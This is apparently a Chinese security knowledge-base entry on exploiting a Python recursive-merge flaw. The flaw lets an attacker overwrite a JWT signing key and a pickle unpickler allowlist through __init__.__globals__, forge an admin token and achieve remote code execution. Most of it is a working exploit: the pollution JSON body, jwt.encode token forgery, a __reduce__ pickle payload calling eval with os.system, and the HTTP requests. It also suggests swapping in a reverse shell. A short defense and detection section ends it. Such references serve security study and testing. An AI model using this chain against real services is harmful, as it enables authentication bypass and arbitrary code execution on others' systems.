---
id: web-python-deserialization-merge-pollution-unpickler-whitelist-jwt-rce
title: Python merge 污染改写模块全局：JWT 密钥被换后伪造 admin 令牌，pickle 白名单被改成 builtins.eval 后反序列化 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: merge-pollution-unpickler-whitelist-jwt
tags:
- python
- pickle
- deserialization
- prototype-pollution
- class-pollution
- globals
- restricted-unpickler
- allowlist
- jwt
- secret-key
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1147
  verified_at: '2026-12-13T11:05:49+08:00'
  notes: 已对照原文全文与2张截图核对：merge污染经__init__.__globals__改secret_key与safe_modules/safe_names、再伪造JWT访问upload并pickle RCE的链条与源码一致；原文污染载荷与find_class逻辑不自洽处已按代码语义还原
url: /docs/web/python/deserialization/web-python-deserialization-merge-pollution-unpickler-whitelist-jwt-rce/
draft: false
kb_aliases:
- 原型链污染改 pickle 白名单
- __init__.__globals__ 覆写 safe_names
- find_class getattr(builtins) 白名单绕过
- 污染 secret_key 伪造 JWT
- 注册接口 merge 污染打反序列化端点
---

## 一句话结论

当注册等入口把用户 JSON 递归 `merge` 进普通对象且不拦双下划线属性时，可沿 `instance.__init__.__globals__` 进入模块全局字典，一次性覆写 JWT 签名密钥与 pickle 反序列化白名单：用已知密钥伪造 `role=admin` 的 HS256 令牌通过鉴权，再把白名单改成 `builtins`/`eval`，`find_class` 按名字返回 `getattr(builtins, name)`，携带 `GLOBAL builtins eval` 的 pickle 即被当作可信对象还原，`REDUCE` 调到 `eval` 执行任意代码。

## 原理

- **merge 为什么会走进模块全局**：典型脆弱写法对每个 key 先判 `hasattr(dst, key)`，为真且 value 是 dict 就 `getattr(dst, key)` 递归，否则 `setattr`/`dst[key]=v`。Python 实例天然有 `__init__`，绑定方法对象又会把属性访问代理到其底层函数，于是 `hasattr(user, "__init__")` 为真；再对函数取 `__globals__` 就拿到定义模块的全局命名空间字典（与 `globals()` 是同一对象）。JSON 嵌套 dict 驱动递归，最后一层字符串/列表/布尔值直接写入该字典。
- **为什么能伪造管理员令牌**：模块里的 `secret_key` 只是一个可变全局名字，HS256 的签发与验签都用 `str(secret_key)` 作 HMAC 密钥。把它改成攻击者已知的字符串后，鉴权装饰器仍会把 Cookie 里的 JWT 正常验签通过，攻击者只需自签 `{"role":"admin","exp":...}` 即可访问受保护路由。
- **为什么白名单会被绕过**：受限反序列化器常见实现是
  ```python
  def find_class(self, module, name):
      if module in safe_modules and name in safe_names:
          return getattr(builtins, name)
      raise pickle.UnpicklingError(...)
  ```
  这里的 `module in safe_modules` 只是字符串成员判断，并不真正解析模块；`name in safe_names` 通过后返回的是 `builtins` 模块里同名的属性。因此把 `safe_modules` 改成任意字符串（如 `["builtins"]`）、把 `safe_names` 改成 `["eval"]`，`GLOBAL builtins eval` 就会得到 `builtins.eval`，而不是被拒绝的模块属性。
- **为什么最终是 RCE**：pickle 的 `GLOBAL` + `REDUCE` 会用 `find_class` 返回的 callable 和栈上参数调用它。`__reduce__` 返回 `(eval, ("__import__('os').system('id')",))` 的载荷在普通 `pickle.dumps` 下正是 `GLOBAL builtins eval`，服务端还原时等价于执行该表达式字符串。
- 两个 sink（JWT 校验与 pickle 加载）共用同一模块命名空间，因此一次污染的修改在同进程内对所有后续请求生效。

## 触发条件

- 应用存在把用户可控嵌套 JSON 递归合并进对象的入口，合并逻辑使用 `hasattr`/`getattr`/`setattr`（或 `__dict__` 递归），且不拒绝 `__` 开头/结尾的 key。
- 目标实例所属模块同时定义了安全敏感的可变全局：JWT 密钥、反序列化白名单、命令白名单等。
- JWT 使用对称算法（HS256）且密钥取自该全局；反序列化器是自定义 `find_class` 白名单实现，且把白名单变量存在模块级可变容器里（set/list/dict）。
- 反序列化入口在鉴权后可达（如上传播接口），攻击者能先完成污染再伪造令牌访问。

## 利用步骤

1. 在注册/资料更新等 merge 入口提交带 dunder 的 JSON，确认污染生效（例如再登录时行为变化、或白名单被改后报错信息变化）。
2. 覆写密钥与白名单：
   ```json
   {"username":"attacker","password":"p",
    "__init__":{"__globals__":{
      "secret_key":"attacker_known_secret",
      "safe_modules":["builtins"],
      "safe_names":["eval"]}}}
   ```
3. 用已知密钥自签管理员令牌：
   ```python
   import jwt, time
   token = jwt.encode({"user":"attacker","role":"admin","exp":int(time.time())+300},
                      "attacker_known_secret", algorithm="HS256")
   ```
4. 携带该令牌 Cookie 访问上传/反序列化路由，提交 pickle 载荷：
   ```python
   import pickle
   class P:
       def __reduce__(self):
           return eval, ("__import__('os').system('id')",)
   open("p.pkl","wb").write(pickle.dumps(P()))
   ```
   服务端 `find_class("builtins","eval")` 返回 `builtins.eval`，`REDUCE` 执行命令。
5. 将命令换成读 flag/反弹 shell 等；若合并入口分进程（多 worker），需对每个进程各污染一次。

## PoC

```text
POST /register HTTP/1.1
Content-Type: application/json

{"username":"attacker","password":"p","__init__":{"__globals__":{"secret_key":"s3cr3t","safe_modules":["builtins"],"safe_names":["eval"]}}}
```

```python
# 伪造令牌 + 生成 pickle
import jwt, time, pickle
token = jwt.encode({"user":"attacker","role":"admin","exp":int(time.time())+300}, "s3cr3t", algorithm="HS256")

class P:
    def __reduce__(self):
        return eval, ("__import__('os').system('id')",)

payload = pickle.dumps(P())
```

```http
POST /upload HTTP/1.1
Cookie: token=<token>
Content-Type: multipart/form-data

file=<payload.pkl>
```

说明：载荷按上述 `find_class` 结构最小化构造；若白名单原实现按 `(module,name)` 元组匹配或返回真实模块属性，则需相应调整污染目标（见变体）。

## 变体与关联

- 变体（起点）：实例上直接 `__init__` 与经由 `__class__.__init__` 等价；也可走 `__class__.__base__` 改类属性、或 `__class__.__globals__` 直接到模块字典。
- 变体（白名单形态）：`find_class` 返回 `getattr(builtins, name)` 时，白名单 `eval`/`exec`/`getattr`/`__import__` 任意一个都足以 RCE；若实现是 `super().find_class(module,name)`，则需把真实危险模块名（`os`、`subprocess`）与属性写入白名单，或改为放行 `builtins.getattr` 再走属性链。
- 变体（令牌侧）：Flask 签名 session 的 `secret_key`、自定义 HMAC 校验的密钥、加密 Cookie 的 key 都可用同样方式覆盖后伪造。
- 关联：[[web-python-recursive-merge-class-pollution-globals-rce]]（同一 merge 污染原语，sink 是 Flask secret_key 与命令白名单）；[[web-python-deserialization-restricted-unpickler-getattr-bypass]]（白名单预先放行 `getattr` 的绕过；本卡是攻击者改写白名单本身）。
- 边界：JSON 只能写入可序列化的值，无法注入函数对象；多进程部署污染只影响被写入的那个进程；若白名单在调用时从不可变配置或每次请求重新加载，则污染不持久。

## 检测与防御

- 根本修复：不要用通用递归 merge 处理用户输入；改为显式字段白名单或 Pydantic 等模型校验，丢弃未声明字段。
- 若必须递归：拒绝所有 `__` 开头的 key、拒绝非预期类型，并避免把安全敏感配置放在模块级可变全局中。
- JWT：密钥从环境/密钥管理服务加载并保持不可变，运行期检测异常修改；优先使用非对称签名并在验签端固定算法。
- 反序列化：不要反序列化不可信 pickle；必须使用时用严格的类白名单且禁止 `builtins`/函数对象，白名单容器设为不可变并在每次调用时校验完整性。
- 检测：注册/更新请求体出现 `__init__`、`__globals__`、`__class__`、`__base__` 等 key；进程内全局字典被异常改写；签名密钥与白名单在运行期发生变化；短时间注册后即出现高权限令牌访问上传接口。
